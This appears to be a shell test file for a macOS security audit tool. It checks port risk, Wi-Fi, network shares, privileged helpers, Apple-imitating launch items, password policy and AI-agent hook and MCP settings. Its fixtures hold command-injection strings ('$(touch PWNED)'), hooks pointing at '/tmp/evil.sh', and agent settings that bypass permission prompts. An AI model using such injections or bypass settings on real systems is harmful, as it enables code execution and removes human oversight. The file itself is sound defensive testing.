check "1.7 S6 a failed stat records a skip" [ "$(cut -f2,4 "$E/s6/skips")" = $'SSH server file modes\tMA-SHARING-027' ]

# P: risky ports on reachable listeners. listener_findings takes every input as an argument, so no case runs curl, ps, or codesign.
check "1.7 P1 tcp 6379 is HIGH Redis" [ "$(port_risk tcp 6379)" = $'HIGH\tRedis' ]
check "1.7 P1 tcp 5432 is MEDIUM PostgreSQL" [ "$(port_risk tcp 5432)" = $'MEDIUM\tPostgreSQL' ]
check "1.7 P1 udp 11211 is HIGH Memcached" [ "$(port_risk udp 11211)" = $'HIGH\tMemcached' ]
check "1.7 P1 udp 514, udp 69, tcp 69, tcp 80, tcp 443 give nothing" [ -z "$(port_risk udp 514)$(port_risk udp 69)$(port_risk tcp 69)$(port_risk tcp 80)$(port_risk tcp 443)" ]
check "1.7 P1 an empty or non-numeric port gives nothing, with no shell error" [ -z "$(port_risk tcp '' 2>&1)$(port_risk tcp 'a b' 2>&1)$(port_risk tcp '$(id)' 2>&1)" ]
lf() { listener_findings "$@" | cut -f1,2 | paste -sd' ' -; }
check "1.7 P2 Redis on all interfaces: one HIGH, no MA-NETWORK-002" [ "$(lf tcp '*' 6379 /usr/local/bin/redis-server 'Team X' 000)" = $'MA-NETWORK-010\tHIGH' ]
check "1.7 P2 the text names the service, address, and program" [ "$(listener_findings tcp '*' 6379 /usr/local/bin/redis-server 'Team X' 000 | cut -f3)" = "Redis port 6379 is reachable from other devices on *.6379 (redis-server)." ]
check "1.7 P3 a LAN address on 5432 is MEDIUM" [ "$(lf tcp 192.168.1.5 5432 /opt/pg/bin/postgres 'Team Y' 000)" = $'MA-NETWORK-010\tMEDIUM' ]
check "1.7 P4 Apple nfsd on 2049 gives nothing" [ -z "$(lf tcp '*' 2049 /usr/sbin/nfsd Apple 000)" ]
check "1.7 P5 no program on 2049 and 111 gives nothing" [ -z "$(lf tcp '*' 2049 '' missing 000)$(lf udp '*' 111 '' missing -)" ]
check "1.7 P5 no program on 6379 is HIGH" [ "$(lf tcp '*' 6379 '' missing 000)" = $'MA-NETWORK-010\tHIGH' ]
check "1.7 P6 launchd on 23 is HIGH" [ "$(lf tcp '*' 23 /sbin/launchd Apple 000)" = $'MA-NETWORK-010\tHIGH' ]
check "1.7 P6 launchd on 111 gives nothing" [ -z "$(lf tcp '*' 111 /sbin/launchd Apple 000)" ]
check "1.7 P6 a program named launchd elsewhere is rated on 111" [ "$(lf tcp '*' 111 /tmp/launchd 'Team Z' 000)" = $'MA-NETWORK-010\tMEDIUM' ]
check "1.7 P7 non-Apple on 8080 is MA-NETWORK-002, as before" [ "$(listener_findings tcp '*' 8080 /opt/x/srv 'Team X' 404)" = $'MA-NETWORK-002\tINFO\tNon-Apple listener on all interfaces: *.8080 (srv, HTTP 404).' ]
check "1.7 P8 9200 with HTTP 200 gives MA-NETWORK-001 and MA-NETWORK-010" [ "$(lf tcp '*' 9200 /opt/es/bin/java 'Team X' 200 | tr ' ' '\n' | sort | paste -sd' ' -)" = $'MA-NETWORK-001\tMEDIUM MA-NETWORK-010\tHIGH' ]
check "1.7 P8 the MA-NETWORK-001 text is unchanged" [ "$(listener_findings tcp '*' 9200 /opt/es/bin/java 'Team X' 200 | grep '^MA-NETWORK-001' | cut -f3)" = "Non-Apple listener answers HTTP 200 without a login on *.9200 (/opt/es/bin/java). Check whether it needs authentication." ]
check "1.7 P9 UDP 11211 is HIGH and not MA-NETWORK-009" [ "$(lf udp '*' 11211 /opt/mc/memcached 'Team X' -)" = $'MA-NETWORK-010\tHIGH' ]
check "1.7 P9 UDP 69 gives MA-NETWORK-009 only, with the unchanged text" [ "$(listener_findings udp '*' 69 /opt/t/tftpd 'Team X' -)" = $'MA-NETWORK-009\tINFO\tNon-Apple UDP listener on all interfaces: *.69 (tftpd).' ]
( cd "$E" && listener_findings tcp '*' 6379 "$(printf '/tmp/a$(touch PWNED)\nb')" unsigned 000 ) > "$E/p10"
check "1.7 P10 a hostile process name gives one row" [ "$(grep -c . "$E/p10")" -eq 1 ]
check "1.7 P10 no PWNED file" [ ! -e "$E/PWNED" ]

# W: Wi-Fi security. The fixture holds an SSID and a BSSID that must never reach the output.
gs() { printf '<dictionary> {\n  BSSID : 00:11:22:33:44:55\n  InterfaceType : WiFi\n  SSID : home-net\n%s}\n' "${1:+  Security : $1
}"; }
check "1.7 W1 WPA3_SAE is read" [ "$(gs WPA3_SAE | wifi_sec)" = WPA3_SAE ]
check "1.7 W1 WPA3_SAE gives no finding" [ -z "$(wifi_sev WPA3_SAE)" ]
check "1.7 W2 Open, None, and WEP are MEDIUM" [ "$(wifi_sev Open)$(wifi_sev None)$(wifi_sev WEP)" = MEDIUMMEDIUMMEDIUM ]
check "1.7 W2 WPA_PSK is LOW" [ "$(wifi_sev WPA_PSK)" = LOW ]
check "1.7 W2 WPA2_PSK and WPA2_WPA3 give nothing" [ -z "$(wifi_sev WPA2_PSK)$(wifi_sev WPA2_WPA3)" ]
printf 'en1\tWi-Fi\nen0\tEthernet\n' > "$E/hwp"
( ipconfig() { gs ""; }; e17 w3 wifi_report "$E/hwp" )
check "1.7 W3 no Security line reads not connected" grep -qx -- '- Wi-Fi security: not connected' "$E/w3/body"
check "1.7 W3 no finding" [ ! -s "$E/w3/find" ]
( ipconfig() { gs WEP; }; e17 w4 wifi_report "$E/hwp" )
check "1.7 W4 the finding fires for WEP" grep -q $'^MEDIUM\tMA-NETWORK-011\t' "$E/w4/find"
check "1.7 W4 no SSID or BSSID anywhere" [ -z "$(cat "$E/w4/body" "$E/w4/find" | grep -E 'home-net|00:11:22')" ]
printf 'en0\tEthernet\n' > "$E/hwp5"
check "1.7 W5 no Wi-Fi port gives no device" [ -z "$(wifi_device "$E/hwp5")" ]
e17 w5 wifi_report "$E/hwp5"
check "1.7 W5 the line reads no Wi-Fi device" grep -qx -- '- Wi-Fi security: no Wi-Fi device' "$E/w5/body"
( ipconfig() { return 1; }; e17 w6a wifi_report "$E/hwp" )
( ipconfig() { :; }; e17 w6b wifi_report "$E/hwp" )
check "1.7 W6 a failed ipconfig reads unreadable and records a skip" [ "$(grep -c 'Wi-Fi security: unreadable' "$E/w6a/body")$(cut -f2,4 "$E/w6a/skips")" = $'1Wi-Fi security\tMA-NETWORK-011' ]
check "1.7 W6 empty output records a skip" [ "$(cut -f2 "$E/w6b/skips")" = "Wi-Fi security" ]
# N: mounted network shares.
cat > "$E/mnt" <<'EOF'
/dev/disk3s5 on /System/Volumes/Data (apfs, local, journaled, nobrowse, protect, root data)
//alice@nas.local/share on /Volumes/share (smbfs, nodev, mounted by alice)
//WORK;bob:pw@srv/x on /Volumes/x (smbfs)
nas:/export on /private/nfs (nfs)
//carol@afp.example/docs on /Volumes/docs (afpfs, nodev)
//nas/s on /Volumes/My Share (old) (smbfs, nodev)
EOF
net_shares < "$E/mnt" > "$E/n1"
check "1.7 N1 network rows only" [ "$(cut -f1,2 "$E/n1" | paste -sd, -)" = $'smbfs\tnas.local,smbfs\tsrv,nfs\tnas,afpfs\tafp.example,smbfs\tnas' ]
check "1.7 N1 no user, domain, password, share path, or option" [ -z "$(grep -E 'alice|bob|pw|WORK|carol|nas.local/share|mounted by|nodev|apfs' "$E/n1")" ]
check "1.7 N2 a mount point with spaces and a parenthesis stays whole" grep -q $'^smbfs\tnas\t/Volumes/My Share (old)$' "$E/n1"
( mount() { head -1 "$E/mnt"; }; e17 n3a shares_report )
check "1.7 N3 no network mounts reads none" grep -qx -- '- Mounted network shares (type, server, mount point): none' "$E/n3a/body"
( mount() { return 1; }; e17 n3b shares_report )
check "1.7 N3 a failed mount reads unreadable and records a skip" [ "$(grep -c 'shares: unreadable' "$E/n3b/body")$(cut -f2 "$E/n3b/skips")" = "1Network shares" ]
printf '%s\n' '//a on bob:pw@host/x on /Volumes/x (smbfs)' 'nas:/e on f on /mnt (nfs)' | net_shares > "$E/n4"
check "1.7 N4 a source that holds ' on ' gives the host and the last mount point" [ "$(paste -sd, - < "$E/n4")" = $'smbfs\thost\t/Volumes/x,nfs\tnas\t/mnt' ]
check "1.7 N4 no user, password, or source path fragment in the output" [ -z "$(grep -E 'bob|pw|/e|f on' "$E/n4")" ]

# H: unsigned privileged helpers.
printf '%s\t%s\n' /L/a unsigned /L/b 'ad hoc' /L/c 'Team ABCDE12345' /L/d Apple > "$E/h1"
check "1.7 H1 unsigned and ad hoc only" [ "$(helper_findings < "$E/h1" | cut -f1,3 | paste -sd'|' -)" = $'MA-PERSISTENCE-024\tPrivileged helper /L/a is unsigned; it runs as root when an app asks for it.|MA-PERSISTENCE-024\tPrivileged helper /L/b is ad hoc; it runs as root when an app asks for it.' ]
mkdir -p "$E/phd"; printf 'x' > "$E/phd/h2"
( sig() { echo unreadable; }; e17 h2 helpers_report "$E/phd" )
check "1.7 H2 an unreadable signature gives no finding" [ ! -s "$E/h2/find" ]
check "1.7 H2 an unreadable signature records a skip" [ "$(cut -f2,4 "$E/h2/skips")" = $'Privileged helper signatures\tMA-PERSISTENCE-024' ]
mkdir -p "$E/ph3"; printf '#!/bin/sh\n' > "$E/ph3/Vendor Helper"
e17 h3 helpers_report "$E/ph3"
check "1.7 H3 a name with a space keeps its whole path" grep -qF "$E/ph3/Vendor Helper"$'\tunsigned' "$E/h3/tmp/phs"
check "1.7 H3 the finding names the whole path" grep -qF "Privileged helper $E/ph3/Vendor Helper is unsigned" "$E/h3/find"
# L: launch items that imitate Apple.
check "1.7 L1 an Apple label with a team-signed program" [ "$(apple_label_judge com.apple.update /Library/x/up 'Team ABCDE12345' - -)" = $'MA-PERSISTENCE-025\tMEDIUM' ]
check "1.7 L2 unsigned, missing, or unreadable program" [ "$(for s in unsigned missing unreadable; do apple_label_judge com.apple.x /x/p "$s" - -; done | grep -c MA-PERSISTENCE-025)" -eq 3 ]
check "1.7 L3 bash with an unsigned script" [ -n "$(apple_label_judge com.apple.x /bin/bash Apple /tmp/s.sh unsigned)" ]
check "1.7 L4 sh with inline code" [ -n "$(apple_label_judge com.apple.x /bin/sh Apple - -)" ]
check "1.7 L5 an Apple-signed program in a system folder fires (J1)" [ -n "$(apple_label_judge com.apple.x /usr/libexec/x Apple - -)" ]
check "1.7 L6 a vendor label with an unsigned program" [ -z "$(apple_label_judge com.vendor.x /x/p unsigned - -)" ]
check "1.7 L7 an Apple-signed copy of a shell outside the system folders" [ -n "$(apple_label_judge com.apple.x /Users/Shared/updater Apple - -)" ]
check "1.7 L8 tcsh with inline code" [ -n "$(apple_label_judge com.apple.x /bin/tcsh Apple - -)" ]
check "1.7 L8 env as the program" [ -n "$(apple_label_judge com.apple.x /usr/bin/env Apple /tmp/s unsigned)" ]
check "1.7 L9 a versioned perl" [ -n "$(apple_label_judge com.apple.x /usr/bin/perl5.34 Apple - -)" ]
check "1.7 L9 a versioned tclsh" [ -n "$(apple_label_judge com.apple.x /usr/bin/tclsh8.5 Apple - -)" ]
check "1.7 L9 expect" [ -n "$(apple_label_judge com.apple.x /usr/bin/expect Apple - -)" ]
check "1.7 L9 an Apple-signed program under /usr/local" [ -n "$(apple_label_judge com.apple.x /usr/local/bin/updater Apple - -)" ]
check "1.7 L9 an Apple-signed program under /usr/libexec fires (J1)" [ -n "$(apple_label_judge com.apple.x /usr/libexec/x Apple - -)" ]
check "1.7 L9 an Apple-signed launcher fires (J1)" [ -n "$(apple_label_judge com.apple.x /usr/bin/nohup Apple - -)" ]
mkdir -p "$E/ip"; touch "$E/ip/python3" "$E/ip/perl5"
check "1.7 L9 a pattern is not expanded against the working folder" [ "$(cd "$E/ip" && interp_prog /x/python3.9 && interp_prog /x/perl5.34 && echo yes)" = yes ]

# Y: password policy. Y1 is the development Mac's output without the localized descriptions.
printf '%s\n' 'Getting global account policies' '<?xml version="1.0" encoding="UTF-8"?>' \
  '<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">' '<plist version="1.0">' \
  '<dict><key>policyCategoryPasswordContent</key><array><dict><key>policyContent</key>' \
  "<string>policyAttributePassword matches '^\$|.{4,}+'</string>" \
  '<key>policyIdentifier</key><string>com.apple.defaultpasswordpolicy</string></dict></array></dict></plist>' > "$E/y1"
check "1.7 Y1 the development Mac output" [ "$(pw_policy "$E/y1" | paste -sd'|' -)" = "minimum length: 4 (blank allowed)|lockout: not set" ]
( pwpolicy() { cat "$E/y1"; }; e17 y1r pw_report )
check "1.7 Y1 the report lines" [ "$(paste -sd'|' - < "$E/y1r/body")" = "- Password policy, minimum length: 4 (blank allowed)|- Password policy, lockout: not set" ]
printf '%s\n' 'Getting global account policies' '<?xml version="1.0" encoding="UTF-8"?>' '<plist version="1.0"><dict>' \
  '<key>policyCategoryPasswordContent</key><array>' \
  "<dict><key>policyContent</key><string>policyAttributePassword matches '.{12,}+'</string></dict>" \
  "<dict><key>policyContent</key><string>policyAttributePassword matches '(.*[0-9].*){1,}+'</string></dict>" \
  '</array></dict></plist>' > "$E/y2"
check "1.7 Y2 a complexity rule does not count" [ "$(pw_policy "$E/y2" | head -1)" = "minimum length: 12" ]
printf '%s\n' 'Getting global account policies' '<?xml version="1.0" encoding="UTF-8"?>' '<plist version="1.0"><dict>' \
  '<key>policyCategoryAuthentication</key><array><dict>' \
  '<key>policyContent</key><string>policyAttributeFailedAuthentications &lt; policyAttributeMaximumFailedAuthentications</string>' \
  '<key>policyParameters</key><dict><key>policyAttributeMaximumFailedAuthentications</key><integer>10</integer></dict>' \
  '</dict></array></dict></plist>' > "$E/y3"
check "1.7 Y3 the MDM lockout form" [ "$(pw_policy "$E/y3" | paste -sd'|' -)" = "minimum length: not set|lockout: after 10 failed attempts" ]
printf 'Getting global account policies\nnot a plist\n' > "$E/y4"
check "1.7 Y4 output that is not a plist fails" not pw_policy "$E/y4"
( pwpolicy() { :; }; e17 y4a pw_report )
( pwpolicy() { cat "$E/y4"; }; e17 y4b pw_report )
check "1.7 Y4 empty output records a skip and two unreadable lines" [ "$(cut -f2 "$E/y4a/skips")$(grep -c ': unreadable (' "$E/y4a/body")" = "Password policy2" ]
check "1.7 Y4 a non-plist records a skip" [ "$(cut -f2 "$E/y4b/skips")" = "Password policy" ]

# A: AI-agent hooks, MCP servers, and confirmation settings. Every fixture goes to one osascript call (TR9).
A="$E/agents"; mkdir -p "$A/home"
cat > "$A/user.json" <<'EOF'
{"hooks": {
  "PreToolUse": [{"hooks": [{"type": "command", "command": "bash /Users/x/.claude/hooks/check.sh --token SECRET1"}]}],
  "PostToolUse": [{"matcher": "Bash", "hooks": [{"type": "command", "command": "API_KEY=SECRET5 node hook.js"}, {"type": "command", "command": "TOKEN=a/SECRET6 run"}, {"type": "command", "command": "\"$HOME/x y/run.sh\" go"}]}],
  "Stop": [{"hooks": [{"type": "command", "command": "/tmp/x.sh"}, {"type": "command", "command": "bash /Users/Shared/y.sh"}, {"type": "command", "command": "~/.claude/hooks/ok.sh"}, {"type": "command", "command": "echo done >> /tmp/hook.log"}]}],
  "SessionStart": [{"hooks": [{"type": "command", "command": "$HOME/Downloads/a.sh"}, {"type": "command", "command": "~/Downloads/b.sh"}, {"type": "command", "command": "HOMEDIR/Downloads/c.sh"}, {"type": "command", "command": "\"/tmp/q.sh\""}]}],
  "PreCompact": [{"hooks": [{"type": "command", "command": "python3 /tmp/x.py"}]}],
  "SubagentStop": [{"hooks": [{"type": "command", "command": "CREDS=\"user s3cr3tPart extra\" node /x/h.js"}, {"type": "command", "command": "TOKEN=abc\\ secretPart2 run"}, {"type": "command", "command": "K='one s3cr3tSingle two' node /x/h.js"}, {"type": "command", "command": "CREDS=\"a b\" /tmp/n.sh"}, {"type": "command", "command": "A=\"x\" node /x/h.js"}, {"type": "command", "command": "A=$(echo tok ) node /x/h.js"}, {"type": "command", "command": "B=`echo tok2 ` run"}, {"type": "command", "command": "A=$(x y) /Users/Shared/z.sh"}]}],
  "PrefixShapes": [{"hooks": [{"type": "command", "command": "A=\\\"x\" SECRETa \"y node"}, {"type": "command", "command": "A=\\'x' SECRETb 'y node"}, {"type": "command", "command": "A=${T:-a SECRETc b} node"}, {"type": "command", "command": "A=$'x\\' SECRETd ' node"}, {"type": "command", "command": "A=\"${X:-\"a SECRETk b\"}\" node"}, {"type": "command", "command": "A=abc SECRETe node"}, {"type": "command", "command": "A=abc\u000bSECRETf node"}, {"type": "command", "command": "A=abc\u000cSECRETg node"}, {"type": "command", "command": "A=$[ SECRETh ] node"}, {"type": "command", "command": "A=\\\"x\" y \"z /tmp/evil.sh"}, {"type": "command", "command": "A=${T:-a b} /tmp/evil2.sh"}, {"type": "command", "command": "FOO=bar node /x/h.js"}, {"type": "command", "command": "node /x/h.js"}]}],
  "ShellForms": [{"hooks": [{"type": "command", "command": "A+=x /tmp/evil.sh"}, {"type": "command", "command": "A[0]=x /tmp/evil.sh"}, {"type": "command", "command": "2>&1 /tmp/evil.sh"}, {"type": "command", "command": ">/dev/null /tmp/evil.sh"}, {"type": "command", "command": "</dev/null A=x /tmp/evil.sh"}, {"type": "command", "command": "env A=x /tmp/evil.sh"}, {"type": "command", "command": "env A=x /x/h.js"}]}],
  "EnvForms": [{"hooks": [{"type": "command", "command": "env A=\"x y\" /tmp/evil.sh"}, {"type": "command", "command": "env \"A=x y\" /tmp/evil.sh"}, {"type": "command", "command": "env A=x node /tmp/x.js"}]}],
  "SessionEnd": [{"hooks": [{"type": "command", "command": "\"/bin/bash\" /tmp/x.sh"}, {"type": "command", "command": "'/bin/bash' /tmp/y.sh"}]}],
  "Notification": [{"hooks": [{"type": "http", "url": "https://h.example/SECRET8"}, {"type": "prompt", "prompt": "SECRET9"}]}],
  "Ev\tx`$(touch PWNED)\nnext": [{"hooks": [{"type": "command", "command": "true"}]}],
  "Nul\u0000ev": [{"hooks": [{"type": "command", "command": "/tmp/w.sh"}]}]
 },
 "permissions": {"defaultMode": "bypassPermissions", "allow": ["Bash(*)", "Bash", "Bash(git status)"]}}
EOF
sed -i "" "s#HOMEDIR#$A/home#" "$A/user.json"
cat > "$A/managed.json" <<'EOF'
{"permissions": {"defaultMode": "auto", "allow": ["Bash(git status)"]}, "skipDangerousModePermissionPrompt": true}
EOF
cat > "$A/claude.json" <<'EOF'
{"mcpServers": {"top": {"command": "node", "args": ["/abs/top.js"]},
  "envy": {"command": "/opt/bin/srv", "args": ["--key", "SECRET3"], "env": {"API_KEY": "SECRET2"}},
  "r1": {"type": "http", "url": "https://mcp.example.com/path?token=SECRET4", "headers": {"Authorization": "Bearer SECRET10"}},
  "r2": {"type": "sse", "url": "https://user:SECRET7@mcp2.example.com/", "headers": {"X": "SECRET11"}},
  "r3": {"type": "http", "url": "http://exa mple.com/"},
  "S\tx`$(touch PWNED)\nnext": {"command": "/tmp/evil"}},
 "projects": {"/Users/x/SECRETPROJ1": {"mcpServers": {"p1": {"command": "uvx", "args": ["pkg==1.0"]}}},
              "/Users/x/SECRETPROJ2": {"mcpServers": {"p2": {"command": "node", "args": ["/abs/p2.js"]}}}}}
EOF
cat > "$A/desktop.json" <<'EOF'
{"mcpServers": {
  "u1": {"command": "npx", "args": ["-y", "@scope/pkg"]}, "u2": {"command": "npx", "args": ["-y", "pkg"]},
  "u3": {"command": "npx", "args": ["pkg@latest"]}, "u4": {"command": "npx", "args": ["pkg@^1.2"]},
  "u5": {"command": "uvx", "args": ["pkg"]}, "u6": {"command": "pnpm", "args": ["dlx", "pkg"]},
  "k1": {"command": "npx", "args": ["-y", "@scope/pkg@1.2.3"]}, "k2": {"command": "npx", "args": ["-y", "pkg@2"]},
  "k3": {"command": "uvx", "args": ["pkg==1.0"]}, "k4": {"command": "uvx", "args": ["--python", "3.12", "pkg==1.0"]},
  "k5": {"command": "uvx", "args": ["--from", "pkg==1", "cmd"]}, "k6": {"command": "npx", "args": ["-p", "pkg@1", "cmd"]},
  "k7": {"command": "node", "args": ["/abs/server.js"]},
  "fs": {"command": "npx", "args": ["-y", "@modelcontextprotocol/server-filesystem@1.0.0", "~/Downloads"]},
  "pl": {"command": "perl5.34", "args": ["/tmp/s.pl"]}, "ev": {"command": "env", "args": ["A=x", "/tmp/s.sh"]},
  "nul\u0000srv": {"command": "/tmp/z"}}}
EOF
printf '{"mcpServers": {' > "$A/bad.json"; printf '{}' > "$A/empty.json"
( cd "$E" && osascript -l JavaScript -e "$AGENTS_JS" "$A/home" "$INTERP_NAMES" claude-user "$A/user.json" claude-managed "$A/managed.json" \
  claude-json "$A/claude.json" claude-desktop "$A/desktop.json" cursor "$A/bad.json" cursor "$A/missing.json" cursor "$A/empty.json" ) > "$A/rows" 2>"$A/rows.err"
agent_findings < "$A/rows" > "$A/f"
check "1.7 A1 the PreToolUse hook names bash only" grep -q $'^hook\tclaude-user\tPreToolUse\tcommand\tbash\t-$' "$A/rows"
check "1.7 A1 no secret or script name" [ -z "$(grep -E 'SECRET|check\.sh' "$A/rows" "$A/f")" ]
check "1.7 A2 a hook that starts with NAME=VALUE has program ?" [ "$(awk -F'\t' '$3 == "PostToolUse" {print $5}' "$A/rows" | paste -sd, -)" = "?,?,?" ]
check "1.7 A3 /tmp and /Users/Shared hooks get the temp flag" [ "$(awk -F'\t' '$3 == "Stop" {print $5 ":" $6}' "$A/rows" | paste -sd, -)" = "x.sh:temp,bash:temp,ok.sh:-,echo:-" ]
check "1.7 A3 MA-DEVELOPER-003 for each" [ "$(grep -c $'^MA-DEVELOPER-003\tHIGH\tAn AI agent hook in claude-user (event Stop)' "$A/f")" -eq 2 ]
check "1.7 A2 an ambiguous environment prefix gives program ?, and the temp flag only when a word is a temp path" [ "$(awk -F'\t' '$3 == "SubagentStop" {print $5 ":" $6}' "$A/rows" | paste -sd, -)" = "?:-,?:-,?:-,?:temp,?:-,?:-,?:-,?:temp" ]
check "1.7 A2 every prefix shape gives program ?; a temp word adds the flag, and FOO=bar node has none" [ "$(awk -F'\t' '$3 == "PrefixShapes" {print $5 ":" $6}' "$A/rows" | paste -sd, -)" = "?:-,?:-,?:-,?:-,?:-,?:-,?:-,?:-,?:-,?:temp,?:temp,?:-,node:-" ]
check "1.7 A2 MA-DEVELOPER-003 for the two prefix shapes with a temp path" [ "$(grep -c $'^MA-DEVELOPER-003\tHIGH\tAn AI agent hook in claude-user (event PrefixShapes)' "$A/f")" -eq 2 ]
check "1.7 A2 a program ? or env before a /tmp script gets the temp flag; env with a safe script does not" [ "$(awk -F'\t' '$3 == "ShellForms" {print $5 ":" $6}' "$A/rows" | paste -sd, -)" = "?:temp,?:temp,?:temp,?:temp,?:temp,env:temp,env:-" ]
check "1.7 A2 env with a quoted assignment or an interpreter before a /tmp script gets the temp flag" [ "$(awk -F'\t' '$3 == "EnvForms" {print $5 ":" $6}' "$A/rows" | paste -sd, -)" = "env:temp,env:temp,env:temp" ]
check "1.7 A2 MA-DEVELOPER-003 for each env hook" [ "$(grep -c $'^MA-DEVELOPER-003\tHIGH\tAn AI agent hook in claude-user (event EnvForms)' "$A/f")" -eq 3 ]
check "1.7 A2 MA-DEVELOPER-003 for each of those six hooks" [ "$(grep -c $'^MA-DEVELOPER-003\tHIGH\tAn AI agent hook in claude-user (event ShellForms)' "$A/f")" -eq 6 ]
check "1.7 A2 MA-DEVELOPER-003 for each ambiguous hook with a temp path" [ "$(grep -c $'^MA-DEVELOPER-003\tHIGH\tAn AI agent hook in claude-user (event SubagentStop)' "$A/f")" -eq 2 ]
check "1.7 A3 a quoted interpreter path gets the temp flag, program ?" [ "$(awk -F'\t' '$3 == "SessionEnd" {print $5 ":" $6}' "$A/rows" | paste -sd, -)" = "?:temp,?:temp" ]
check "1.7 A3 MA-DEVELOPER-003 for each quoted interpreter hook" [ "$(grep -c $'^MA-DEVELOPER-003\tHIGH\tAn AI agent hook in claude-user (event SessionEnd)' "$A/f")" -eq 2 ]
check "1.7 A3 the three Downloads forms and a quoted path get the temp flag" [ "$(awk -F'\t' '$3 == "SessionStart" {print $6}' "$A/rows" | paste -sd, -)" = temp,temp,temp,temp ]
check "1.7 A4 a log file and a served folder are not temp" grep -q $'^mcp\tclaude-desktop\tfs\tstdio\tnpx\t-$' "$A/rows"
check "1.7 A5 three setting rows for claude-user" [ "$(awk -F'\t' '$1 == "setting" && $2 == "claude-user" {print $3 "=" $4}' "$A/rows" | paste -sd, -)" = "defaultMode=bypassPermissions,allow-all-bash=Bash(*),allow-all-bash=Bash" ]
check "1.7 A5 MA-DEVELOPER-002 once for claude-user" [ "$(grep '^MA-DEVELOPER-002' "$A/f" | cut -f3)" = "AI agent settings in claude-user let the agent act without asking: defaultMode bypassPermissions, allow rule Bash(*), allow rule Bash." ]
check "1.7 A5 auto and the prompt setting are rows only" [ "$(awk -F'\t' '$1 == "setting" && $2 == "claude-managed" {print $3 "=" $4}' "$A/rows" | paste -sd, -)" = "defaultMode=auto,skipDangerousModePermissionPrompt=true" ]
check "1.7 A5 acceptEdits gives no finding" [ -z "$(printf 'setting\tclaude-user\tdefaultMode\tacceptEdits\n' | agent_findings)" ]
check "1.7 A6 MA-DEVELOPER-004 once, naming the six unpinned servers" [ "$(grep '^MA-DEVELOPER-004' "$A/f" | cut -f3)" = "MCP servers in claude-desktop run a package with no exact version, so a start can fetch new code: u1, u2, u3, u4, u5, u6." ]
check "1.7 A6 one MA-DEVELOPER-004 row" [ "$(grep -c '^MA-DEVELOPER-004' "$A/f")" -eq 1 ]
check "1.7 A7 no env or argument secret" [ -z "$(grep -E 'SECRET[23]' "$A/rows")" ]
check "1.7 A8 remote servers show the host only" [ "$(awk -F'\t' '$3 ~ /^r[123]$/ {print $3 ":" $4 ":" $5}' "$A/rows" | paste -sd, -)" = "r1:http:mcp.example.com,r2:sse:mcp2.example.com,r3:http:-" ]
check "1.7 A8 no token, password, path, or header" [ -z "$(grep -E 'SECRET|/path|user:' "$A/rows")" ]
check "1.7 A9 every claude.json server is listed" [ "$(awk -F'\t' '$1 == "mcp" && $2 == "claude-json" {print $3}' "$A/rows" | grep -c .)" -eq 8 ]
check "1.7 A9 no project path" hasnt "$A/rows" SECRETPROJ
check "1.7 A10 one hook row and one server row for the hostile names" [ "$(grep -c 'touch PWNED' "$A/rows")" -eq 2 ]
check "1.7 A10 tabs and newlines replaced" [ "$(awk -F'\t' '/touch PWNED/ {print NF}' "$A/rows" | paste -sd, -)" = 6,6 ]
check "1.7 A10 no PWNED file" [ ! -e "$E/PWNED" ]
check "1.7 A13 a NUL in an event name or a server name gives one intact row" [ "$(grep -cE $'^(hook\tclaude-user\tNul ev\tcommand\tw\.sh|mcp\tclaude-desktop\tnul srv\tstdio\tz)\ttemp$' "$A/rows")" -eq 2 ]
check "1.7 A13 the NUL rows still give MA-DEVELOPER-003" [ "$(grep -cE 'event Nul ev|server nul srv' "$A/f")" -eq 2 ]
iconv_ok() { local f; for f in "$@"; do iconv -f UTF-8 -t UTF-8 "$f" > /dev/null 2>&1 || return 1; done; }
printf '{"hooks": {"E\\u%sv": [{"hooks": [{"type": "command", "command": "/tmp/s.sh"}]}], "AfterSur": [{"hooks": [{"type": "command", "command": "/tmp/after.sh"}]}]}}' d800 > "$A/sur-u.json"
printf '{"mcpServers": {"k\\u%sk": {"command": "/tmp/k"}, "after-srv": {"command": "/tmp/after"}}}' d800 > "$A/sur-d.json"
( cd "$E" && LC_ALL=en_US.UTF-8 osascript -l JavaScript -e "$AGENTS_JS" "$A/home" "$INTERP_NAMES" claude-user "$A/sur-u.json" claude-desktop "$A/sur-d.json" ) > "$A/sur-rows" 2>"$A/sur-rows.err"
( cd "$E" && LC_ALL=en_US.UTF-8 e17 a13s agent_report "$A/sur-rows" ) 2> "$A/sur.err"
check "1.7 A13 a lone surrogate leaves rows that are valid UTF-8" iconv_ok "$A/sur-rows"
check "1.7 A13 a lone surrogate: the hooks block lists every row" [ "$(grep -cE '^claude-user  (E v  command  s\.sh|AfterSur  command  after\.sh)$' "$E/a13s/body")" -eq 2 ]
check "1.7 A13 a lone surrogate: the MCP block lists every row" [ "$(grep -cE '^claude-desktop  (k k  stdio  k|after-srv  stdio  after)$' "$E/a13s/body")" -eq 2 ]
check "1.7 A13 a lone surrogate: both rows give MA-DEVELOPER-003" [ "$(grep -cE 'event E v\)|server k k ' "$E/a13s/find")" -eq 2 ]
check "1.7 A13 a lone surrogate: the report step output is valid UTF-8" iconv_ok "$E/a13s/body" "$E/a13s/find"
check "1.7 A13 a lone surrogate: no illegal byte sequence error" [ -z "$(cat "$A/sur.err" "$A/sur-rows.err" "$E/a13s/body" "$E/a13s/find" | grep 'illegal byte sequence')" ]
check "1.7 A11 one unreadable row, for the bad file" [ "$(grep '^file' "$A/rows")" = "file	$A/bad.json	unreadable" ]
check "1.7 A11 no row for the missing or empty file" [ -z "$(grep -E 'missing\.json|empty\.json' "$A/rows")" ]
( cd "$E" && e17 a11 agent_report "$A/rows" )
check "1.7 A11 the shell records a skip" [ "$(cut -f2 "$E/a11/skips")" = "AI agent settings" ]
check "1.7 A11 the report step runs no text from the files" [ ! -e "$E/PWNED" ]
check "1.7 A12 http and prompt hooks have type and program -" [ "$(awk -F'\t' '$3 == "Notification" {print $4 ":" $5 ":" $6}' "$A/rows" | paste -sd, -)" = "http:-:-,prompt:-:-" ]
IFS=$'\t' read -r _ _ _ A12T A12P A12F <<< "$(grep $'\tNotification\thttp\t' "$A/rows")"
check "1.7 A12 six fields when read with IFS=tab" [ "$A12T:$A12P:$A12F" = "http:-:-" ]
check "1.7 A2 an MCP server that runs env with an assignment before a /tmp script gets the temp flag" [ "$(awk -F'\t' '$1 == "mcp" && $3 == "ev" {print $5 ":" $6}' "$A/rows")" = "env:temp" ]
